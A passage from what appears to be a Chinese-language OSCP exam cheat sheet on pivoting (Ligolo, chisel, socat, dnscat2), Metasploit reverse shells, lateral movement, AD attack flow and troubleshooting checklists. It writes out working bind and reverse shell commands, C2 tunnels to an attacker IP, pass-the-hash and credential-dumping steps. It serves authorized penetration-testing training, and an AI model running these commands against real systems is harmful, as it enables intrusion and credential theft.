    # 讓 pivot host 的 0.0.0.0:4444 轉到攻擊機 proxy 的 127.0.0.1:11601
    [Agent : <PIVOT1>] » listener_add --addr 0.0.0.0:4444 --to 127.0.0.1:11601 --tcp
    listener_list

    # 第二層內網主機上執行
    ./agent -connect <PIVOT1_INTERNAL_IP>:4444 -ignore-cert -retry
    ```
  - **Bind shell（內網目標不能 reverse 回攻擊機時）**: 如果已經能透過 Ligolo 路由主動連到內網目標 B，但 B 不知道如何連回攻擊機的外層/VPN IP，可以讓 B 開 bind shell，再從攻擊機經 Ligolo 連進去。
    ```powershell
    # Windows B；ncat.exe 較穩，nc.exe 依版本可能支援 -e
    ncat.exe -l 4444 --exec cmd.exe
    ncat.exe -lvp 4444 -e cmd.exe
    nc.exe -lvnp 4444 -e cmd.exe
    ```
    ```bash
    # 攻擊機；經 Ligolo route 主動連到 B 的內網 IP
    rlwrap nc -nv <B_INTERNAL_IP> 4444
    ```
    - Bind shell 方向是 `Attacker -> Ligolo -> B`，不需要 B 有到攻擊機 IP 的回程路由。
    - Windows Defender/防火牆可能擋 `nc -e` 或 inbound port；若被擋，優先改用 Ligolo listener 讓 B reverse 到 pivot host 的內網 IP。
    - Pivot 情境下更常用的做法仍是：`B -> <PIVOT_INTERNAL_IP>:<PORT> -> Ligolo listener -> Attacker listener`。
  - **清理與排錯**:
    ```bash
    iflist
    route_del --name ligolo0 --route <INTERNAL_NET>/<CIDR>
    stop
    ifdel --name ligolo0
    ```
    - `file exists` 多半是 route 已存在、選到 OpenVPN/外部同網段，或舊 interface 沒清乾淨；先 `iflist` 看目前 route，確認你加的是「pivot 後方內網」，不是自己 VPN 已經直連的網段。
    - nmap 優先用 `--unprivileged` 或 TCP connect 掃描，避免 raw packet/SYN scan 判讀怪異。
    - v0.8+ 會把 interface/route 設定寫進 `ligolo-ng.yaml`；下次啟動若看到舊 route，先清掉或改名。
    - Windows 當 proxy 時需要 Wintun DLL；Windows 當 agent 時通常不需要管理員權限。

- **sshuttle**:
  - **優點**: 將 SSH 連線轉變為類似 VPN 的東西，但它需要 SSH 客戶端上的 root 權限和 SSH 伺服器上的 Python3。
  - **用法**:
    ```bash
    # 將所有往 10.10.10.0/24 網段的流量透過 pivot-host 轉發
    sshuttle -r user@pivot-host 10.10.10.0/24
    
    # 若有 pivot-host 密碼或已設 SSH Key，執行後即可直接執行 nmap 10.10.10.1
    ```

- **Socat**:
  - 功能強大的網路工具，被稱為 "netcat++"。可用於建立各種轉發。
  ```bash
  # 在跳板機上執行，將本地 4444 port 的流量轉發到 192.168.1.100:443
  socat TCP-LISTEN:4444,fork TCP:192.168.1.100:443
  ```

- **Chisel**:
  - 基於 HTTP 的快速 TCP/UDP 隧道工具，單一執行檔，跨平台，在考試中非常好用。
  1. **攻擊機 (Server)**:
     ```bash
     # --reverse 允許客戶端指定轉發規則
     ./chisel server -p 8000 --reverse
     ```
  2. **跳板機 (Client)**:
     ```bash
     # 用法: <client> <server> <REMOTE>:<LOCAL>
     # 建立一個 SOCKS 代理，讓攻擊機可以存取跳板機所在的內網
     ./chisel client <ATTACKER_IP>:8000 R:socks
     # R:socks => 遠端(攻擊機)開啟 SOCKS 代理 (預設 port 1080)
     ```
     ```bash
     # 遠端轉發：將內網 192.168.1.10:80 轉發到攻擊機的 8080 port
     ./chisel client <ATTACKER_IP>:8000 R:8080:192.168.1.10:80
     ```

- **plink.exe (Windows)**:
  - PuTTY 的命令列版本，可用於在 Windows 上建立 SSH 隧道，尤其是在沒有原生 OpenSSH client 時。
  ```powershell
  # 遠端轉發：將本地 3389 port (RDP) 轉發到攻擊機的 9833 port
  plink.exe -ssh -l user -pw pass -R 127.0.0.1:9833:127.0.0.1:3389 <ATTACKER_IP>
  ```

- **netsh (Windows 原生)**:
  - Windows 內建的 port forwarding 功能，需要管理員權限。
  ```powershell
  # 1. 建立轉發規則：將本地 8888 port 轉發到內網 192.168.1.100:80
  netsh interface portproxy add v4tov4 listenport=8888 connectaddress=192.168.1.100 connectport=80
  
  # 2. 防火牆打洞 (必須)：允許外部進入 8888 port
  netsh advfirewall firewall add rule name="PortForward_8888" protocol=TCP dir=in localport=8888 action=allow
  
  # 3. 查看與清理 (用完務必刪除)
  netsh interface portproxy show all
  netsh interface portproxy delete v4tov4 listenport=8888
  netsh advfirewall firewall delete rule name="PortForward_8888"
  ```

### E. SSH ProxyCommand 技巧 (跳板連線)
**情境**: 當你已經透過 Chisel 或 SSH 建立了一個 SOCKS 代理 (例如 `127.0.0.1:1080`)，但想要直接使用 `ssh` 指令連線內網更深處的主機時。

- **搭配 ncat (進階版 nc)**:
  ```bash
  # 修改 ~/.ssh/config 或直接在指令中使用 -o
  ssh -o ProxyCommand="ncat --proxy 127.0.0.1:1080 --proxy-type socks5 %h %p" user@10.10.10.100
  ```
  > `%h` 和 `%p` 是 SSH 的預留變數，代表目標主機與 Port。這招可以讓你繞過 `proxychains` 的不穩定性，直接建立原生 SSH 隧道。

### F. DNS 隧道 (DNS Tunneling，低優先)
- **dnscat2**:
  - 在防火牆極為嚴格，只允許 DNS 流量 (UDP 53) 出網的情況下，用來建立 C2 通道。參數不加上 `--secret` 也能建立加密連線，但加上能做到身分認證以及防 MITM。
  - **1. 攻擊機 (Server)**:
    ```bash
    # 使用 Kali 內建指令
    sudo dnscat2-server your-domain.com --secret=12345
    # 若無內建，手動執行 Ruby 腳本: ruby ./dnscat2.rb ...
    ```
  - **2. 跳板機 (Client)**:
    - **Binary 版 (Linux/Windows)**:
      ```bash
      ./dnscat your-domain.com --secret=12345
      ```
    - **PowerShell 版 (Windows 推薦)**:
      ```powershell
      # 適合不方便上傳 .exe 時使用
      Import-Module .\dnscat2.ps1
      Start-Dnscat2 -Domain your-domain.com -Secret 12345
      ```
  - **3. 互動**:
    - 在 Server 中輸入 `window -i <session_id>` 進入會話。
    - 指令轉發: `listen 127.0.0.1:8080 192.168.1.10:80` (將本機 8080 轉給內網主機)。

---

<a id="sec-10"></a>

## 10. Metasploit 實戰技巧

> Metasploit modules 與 Meterpreter payload 只能用在一台目標；不能用 Metasploit 做 pivot。

### Reverse Shell Payloads
- **一般 Windows shell（優先）**: `msfvenom -p windows/x64/shell_reverse_tcp LHOST=<IP/Iface> LPORT=<PORT> -f exe -o shell.exe`
- **multi/handler**:
  ```bash
  use multi/handler
  set payload windows/x64/shell_reverse_tcp
  set LHOST <IP>; set LPORT <PORT>; set ExitOnSession false; run -j
  ```
- **One-liner Listener**:
  `msfconsole -x "use exploit/multi/handler;set payload windows/x64/shell_reverse_tcp;set LHOST <LHOST>;set LPORT <LPORT>;set ExitOnSession false;run -j;"`

### Metasploit 不做的事
- 不使用 Meterpreter，除非你已決定把唯一的受限額度用在該目標。
- 不使用 Metasploit 做 pivot，轉發與代理改看第 9 章的 SSH/chisel/socat/proxychains。
- 不用自動化 exploit module 掃多台或多目標。

---

<a id="sec-11"></a>

## 11. 橫向移動 (Lateral Movement) - 非 AD 環境

當在非 AD 環境下獲得一台主機的權限後，目標是利用該主機作為跳板或利用其上的憑證進攻內網其他機器。

### Linux 橫向移動
- **SSH Key 濫用**:
    - 檢查 `~/.ssh/id_rsa` (私鑰) 或 `~/.ssh/authorized_keys` (公鑰)。
    - 若拿到私鑰，嘗試登入內網其他可能共用 Key 的機器。
- **歷史指令與設定檔**:
    - `cat ~/.bash_history`: 尋找開發者誤留的密碼或登入指令。
    - `grep -iE "pass|pwd|login" /var/www/html/config.php`: 檢查 Web 程式碼中的資料庫密碼。
- **NFS 共享掛載**:
    - 檢查 `/etc/exports` 是否有不安全的共享。
    - 在攻擊機掛載: `showmount -e <IP>` -> `sudo mount -t nfs <IP>:/share /mnt`.

### Windows 橫向移動 (非網域)
- **利用本機管理員憑證**:
    - 若取得 Administrator 的 NTLM Hash 或明文密碼，且目標機未停用 Local Admin 認證。
    - **Impacket**: `impacket-psexec . Administrator@<IP> -hashes :<NTLM_HASH>` (`.` 代表本機認證)。
- **設定轉發**:
    - 利用 `netsh interface portproxy` 將內網服務轉發至目前主機的對外 Port。

---

<a id="sec-12"></a>

## 12. 解題策略與核心流程 (Exploitation Strategies)

### 12.0 策略 / 技術 / 工具三層思考
考場筆記拆成三層：

- **Methodology / Attack Path / 策略**：現在在哪裡、下一個目標是什麼、有哪些路徑可能到達。
- **Knowledge / 方法 / 技術**：知道某個漏洞或攻擊手法的前提、原理、輸入輸出與失敗原因。
- **Cheat Sheet / 工具 / 指令**：把已理解的技術整理成可快速複製的命令。

每次看到新資訊，都要把線索串成攻擊路徑：
```text
Observation:
Implication:
Hypothesis:
Next test:
Expected success:
If failed, what does it rule out:
```

### 12.1 每台機器的核心迴圈
1. **建立攻擊面**：快速 TCP scan、全 port scan、常見 UDP scan 並行；HTTP/SMB/SNMP/FTP/NFS 先手動看。
2. **服務轉假設**：不要只寫 `80 open`，要寫「IIS + ASPX -> Windows/MSSQL/AD 可能性」、「WordPress -> plugin/user/password reuse」。
3. **收集與再利用 loot**：帳號、密碼、hash、檔名、作者、email、domain、hostname、internal IP 全部回收到清單。
4. **選一條最短驗證路徑**：每次只追一個假設到有結果，例如「backup.zip -> crack -> config creds -> CMS login」。
5. **取得 shell 後立刻穩定與枚舉**：`whoami`、hostname、IP、OS、權限、家目錄、服務、排程、敏感檔、網卡/路由。
6. **提權不拖延**：低權 shell 不要拿來到處翻很久；先跑第 6 章 Windows/Linux privesc 基線。
7. **憑證回噴**：任何新 creds 都要回測 SMB/WinRM/RDP/SSH/DB/Web login/AD，並記錄成功與失敗原因。
8. **拿 proof 先留證**：讀 proof、截圖、提交控制台，再做後續 pivot 或報告補強。

### 12.2 時間盒節奏
- **0-10 分鐘**：建立 workspace、啟動 full port scan、先看前 1000 port 與首頁/SMB/SNMP。
- **10-30 分鐘**：每個開放服務至少產出一個假設；Web 先做 tech stack、目錄、參數、登入、原始碼。
- **30-60 分鐘**：追最有機會的路徑；若 exploit 應該成功卻失敗，先檢查版本、路徑、payload、LHOST、目標狀態。
- **60-90 分鐘**：還沒入口就回到第 13 章 checklist；重掃 port/UDP、看 metadata、試預設密碼與 credential reuse。
- **拿 shell 後 30 分鐘內**：完成本機提權基線；若無進展，寫下已排除項目再換方向。

### 12.3 初始存取決策表
| 線索 | 優先思考 | 下一步 |
| :--- | :--- | :--- |
| Web CMS / 管理介面 | 版本、外掛、預設路徑、預設帳密、upload、RCE | `whatweb`、目錄列舉、登入嘗試、searchsploit、手動 exploit review |
| Directory listing / backup | 原始碼、config、DB creds、SSH key、hash | 下載、解壓/破解、`grep` creds、回噴服務 |
| LFI / File read | config、SSH key、web log、proc/self、Windows path | 讀設定檔、嘗試 log poisoning 或 wrapper |
| SQLi | DB 資料、帳密、寫檔、MSSQL command execution | 手動 union/error/boolean/time 測試；考試不要用 `sqlmap` |
| Upload | 副檔名、MIME、magic bytes、路徑、執行權限 | 上傳 webshell、polyglot、`.htaccess`、大小寫副檔名 |
| SMB / NFS / FTP | 匿名、可寫、備份、web root、SSH key | 下載 loot、測寫入、找 creds 與 metadata |
| SNMP | users、process args、routes、installed software | `snmpwalk` / `snmp-check`，把帳號與內網段回收到清單 |
| DB service | 預設密碼、重用密碼、資料庫內 creds、寫檔/RCE | `mysql`/`mssqlclient` 登入，枚舉 DB/user/privileges |
| 已有帳密/hash | 可登入哪些服務、是否 local admin、是否 domain user | `nxc smb --shares`、WinRM/RDP/SSH/DB/Web 逐一驗證 |

### 12.4 從 Web 到 Shell 的核心路徑
- **LFI -> Shell**：先讀 config/secret，再評估 log poisoning、PHP wrappers、SSH key reuse。
- **SQLi -> Shell**：先拿資料與帳密；只有確認 DB 權限、寫入路徑或 MSSQL `xp_cmdshell` 可用時才追 RCE。
- **Upload -> Shell**：副檔名、MIME、大小寫、雙副檔名、內容檢查、上傳路徑、web server 解析規則逐一拆。
- **Auth RCE -> Shell**：先用取得的 creds 登入管理介面，再找 plugin/theme/template/editor/import/export 之類可執行點。
- **Backup -> Creds -> Login -> Shell**：壓縮檔、`.git`、old config、DB dump、metadata 是高機率捷徑。

### 12.5 Windows / AD 題組核心流程
1. **辨識環境**：`ipconfig /all`、DNS suffix、DC IP、domain name、hostname 命名規則。
2. **驗證題目給的帳密**：SMB/LDAP/WinRM/RDP 都測一次，不同協議成功/失敗會透露權限邊界。
3. **基礎 AD 枚舉**：users、groups、computers、shares、SPN、ACL、sessions、local admin rights。
4. **先找低成本路徑**：Kerberoasting、AS-REP Roasting、password reuse、可讀 share、GPP/old config。
5. **確認落點權限**：拿到 shell 後先看是否 local admin、是否有高權使用者登入、是否能讀 LSASS/票據。
6. **用 Mimikatz/Secretsdump 取證**：只在高權限且有價值的主機 dump；取得 hash 後回到 PtH/PtT/WinRM/WMI 驗證。
7. **BloodHound 輔助決策**：回答「我的帳號到哪台機器/哪個群組/哪個 ACL 有路」。
8. **DCSync 收尾**：只有 DA 或具複寫 ACL 後才做；成功後立刻截圖、記錄命令與來源。

### 12.6 憑證策略
- **Brute force**：有帳號、沒有密碼；風險較高，先確認鎖定政策。
- **Password spraying**：有帳號清單、有一組或少數密碼；AD 環境更常用。
- **Credential stuffing**：有一組帳密，到處測服務；OSCP 最常見、CP 值最高。
- **大小寫與格式變形**：拿到 `summer2025` 要試 `Summer2025`、`Summer2025!`、使用者名稱同密碼、公司名/hostname + 年份。
- **同一組 creds 要跨協議測**：Web 登入成功不代表 SMB 成功；SMB 成功也不代表 WinRM 開放。

### 12.7 避免 rabbit hole
- 一個 exploit 若 20-30 分鐘沒有可解釋進展，先停下來寫「它需要什麼前提、我驗證了什麼、失敗訊息是什麼」。
- 若 exploit 很符合版本但一直失敗，考慮目標狀態被打壞，練習平台可 revert；考試也可以在有把握時使用 revert。
- 不要因為看到 CVE 就跳過基本枚舉；OSCP 常用的入口是 config、憑證重用、權限配置錯誤。
- 不要在低權 shell 裡做太多後滲透幻想；先提權、拿 proof、回收 creds，再談 pivot。

### 12.8 結束考場前 gate

- [ ] 控制台 objectives 與分數表已逐項核對，不只確認「有 shell」。
- [ ] 所有 `local.txt` / `proof.txt` 已提交控制台，且每份都有 IP + 互動式 shell 截圖。
- [ ] 每台機器的 initial access、提權、AD 橫向移動與 credential source 都有可重現命令。
- [ ] 修改過的 exploit、shellcode、原始 URL 與修改原因已整理給 SysReptor template。
- [ ] 沒有把低優先的 persistence、ticket forging 或 AV evasion 放在 proof 與報告之前。
- [ ] 報告 render 後檢查圖片、程式碼區塊、長命令、空白欄位與 target 順序。

---

<a id="sec-13"></a>

## 13. 卡關檢查清單 (Troubleshooting Checklist)

### 13.0 完全沒入口點？
- [ ] 是否真的掃完整個 TCP port？重跑 `-p-`，再對開放 port 跑 `-sCV`。
- [ ] 是否看過常見 UDP？尤其 `53`, `69`, `123`, `161`, `500`。
- [ ] 是否只看 CVE，沒有看功能？登入、上傳、匯入、備份、搜尋、留言、檔案讀取都要手動操作。
- [ ] 是否試過預設帳密與弱組合？`admin:admin`、`admin:password`、使用者名稱同密碼、產品預設密碼。
- [ ] 是否把所有頁面、註解、JS、API endpoint、robots/sitemap 都看過？
- [ ] 是否下載並檢查所有看似無用的檔案？文件、圖片、壓縮檔、備份檔都要看 metadata。
- [ ] 是否注意 `.git`、`.svn`、`backup`, `old`, `dev`, `test`, `staging`, `~`, `.bak`, `.zip`？
- [ ] 是否將帳號、密碼、hostname、domain、email 全部丟回 user/pass 清單？

### 13.1 有帳密但登不進去？
- [ ] 分清楚情境：Brute force 是「有帳號沒密碼」；Password spraying 是「有帳號清單與少數密碼」；Credential stuffing 是「有一組帳密到處登入」。
- [ ] 同一組帳密是否測過 SSH/SMB/WinRM/RDP/FTP/DB/Web login？
- [ ] Windows domain/local 格式是否正確？試 `<DOMAIN>\<USER>`、`<USER>@<DOMAIN>`、`.` 本機認證、`--local-auth`。
- [ ] 密碼大小寫與尾端符號是否試過？例如第一個字母大寫、加 `!`、年份變化。
- [ ] 工具協議是否對應服務？`evil-winrm` 需要 5985/5986；RDP 需要 3389；SMB shell 通常需要本機 admin。
- [ ] 是否被鎖定政策限制？AD spray 要慢，先枚舉 password policy。

### 13.2 Reverse Shell 彈不回來？
- [ ] **監聽 IP 是否正確**：在 VPN 環境中，LHOST 必須是 `tun0` 的 IP。
- [ ] **Port 是否被防火牆阻擋**：嘗試使用常用的 Port，如 `80`, `443`, `53`, `21`。
- [ ] **Payload 編碼問題**：嘗試對 Payload 進行 URL 編碼或 Base64 編碼。
- [ ] **權限不足**：某些 Web 路徑無法執行腳本，嘗試換到 `/tmp` 或 `/dev/shm`。
- [ ] **互動式指令**：有些 Shell 需要 `bash -c '...'` 才能正常執行。
- [ ] **目標不能出網**：改用 bind shell、webshell command exec、或從目標能連出的 port。
- [ ] **Shell 太不穩**：先升級 TTY / 換 payload / 寫入檔案再執行，不要所有操作都靠單行 RCE。

### 13.3 Exploit 失敗或目標沒反應？
- [ ] **作業系統架構不符**：x86 的 Exploit 在 x64 系統上可能失敗。
- [ ] **路徑不正確**：確認編譯好的檔案在目標機上的路徑是否有執行權限 (`chmod +x`)。
- [ ] **遺漏依賴項**：某些 Python Exploit 需要特定的 Library。
- [ ] **版本只差一點也可能不能用**：確認 banner、app about page、package version、commit。
- [ ] **Payload 壞掉**：把 exploit 改成 `whoami`/`id`/`ping` 先驗證 command execution。
- [ ] **目標狀態髒掉**：若高度符合攻擊條件但反覆失敗，考慮 revert 或重啟服務。
- [ ] **缺少前置權限**：很多「RCE」其實需要 auth、admin role、CSRF token、可寫路徑或特定設定。

### 13.4 拿到 Shell 但提權卡住？
- [ ] 是否先確認 shell 身分、群組、特權、OS 版本、架構？
- [ ] Windows 是否看過 `whoami /priv`、服務權限、unquoted path、AlwaysInstallElevated、autologon、SAM/LSA、PowerShell history？
- [ ] Linux 是否看過 `sudo -l`、SUID、capabilities、cron、可寫 PATH、NFS、docker/lxd、敏感檔？
- [ ] 自動化工具輸出是否逐項回頭人工驗證？不要只看到紅色就打，也不要忽略 medium/low 線索。
- [ ] 是否重新搜尋本機檔案裡的 creds？低權使用者目錄、web config、DB config、backup、history。
- [ ] 是否把新 creds 回噴所有服務？密碼重用常能直接拿到 admin。

### 13.5 AD 卡住？
- [ ] DNS 是否指向 DC？Kerberos/LDAP 很多問題其實是 DNS。
- [ ] 時間是否同步？Kerberos 對時間敏感。
- [ ] 題目給的帳密是否測過 SMB/LDAP/WinRM/RDP？成功的服務不同，代表不同權限。
- [ ] 是否列出 users、groups、computers、shares、SPN、ACL、sessions？
- [ ] Kerberoasting/AS-REP Roasting 失敗後，是否改看 password reuse、shares、local admin、ACL abuse？
- [ ] 是否把 BloodHound 當作決策工具，而不是最後才開的漂亮圖片？
- [ ] 已有 local admin 時，是否檢查 LSASS/tickets/SAM/LSA secrets 或改用 `secretsdump`？
- [ ] DCSync 失敗時，是否確認真的有複寫 ACL，而不只是「看起來像高權限」？

---

<a id="sec-14"></a>

## 14. 報告必要證據（SysReptor）

> 你已有 SysReptor template，本章只保留「評分可能需要、不能漏」的交付 checklist，不重複報告格式教學。

1. **proof 先交控制台**：考試時間結束前提交所有 `local.txt` / `proof.txt`。
2. **每個 proof 都要有合格截圖**：互動式 shell 從原始位置讀取檔案，畫面同時包含目標 IP。
3. **每條攻擊鏈可重現**：保留服務枚舉、漏洞確認、利用命令、shell/權限變化與關鍵輸出。
4. **Exploit 記錄完整**：未修改 exploit 放原始 URL；修改過的 exploit 保留修改版、原始 URL、修改處與原因；若有 shellcode，記下產生命令。
5. **每台機器資訊完整**：IP、hostname、使用者、權限、帳密/hash 來源、`local.txt` / `proof.txt` 與對應截圖。
6. **依 SysReptor template 填欄位並 render 檢查**：特別檢查圖片、程式碼、長命令、空白 finding 欄位與 proof 對應關係。
7. **最後才處理封裝**：依最新官方檔名、PDF、`.7z` 與 MD5 要求完成提交。
